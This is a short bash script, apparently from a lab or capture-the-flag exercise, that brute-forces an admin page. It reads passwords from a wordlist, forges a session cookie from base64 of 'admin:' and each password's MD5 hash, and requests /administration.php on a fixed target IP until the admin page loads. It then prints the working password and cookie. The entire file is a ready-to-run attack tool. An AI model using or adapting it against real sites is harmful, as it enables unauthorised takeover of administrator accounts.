#!/bin/bash
TARGET="10.130.140.158"
PASSFILE=".passwords_list.txt"

while IFS= read -r pass; do
    hash=$(echo -n "$pass" | md5sum | cut -d' ' -f1)
    cookie=$(echo -n "admin:$hash" | base64)
    result=$(curl -s -b "PHPSESSID=$cookie" "http://$TARGET/administration.php")

    echo "[-] Testing: $pass"

    if echo "$result" | grep -qi "Administration Page"; then
        echo "[+] Password found: $pass"
        echo "[+] Cookie: PHPSESSID=$cookie"
        exit 0
    fi

done < "$PASSFILE"
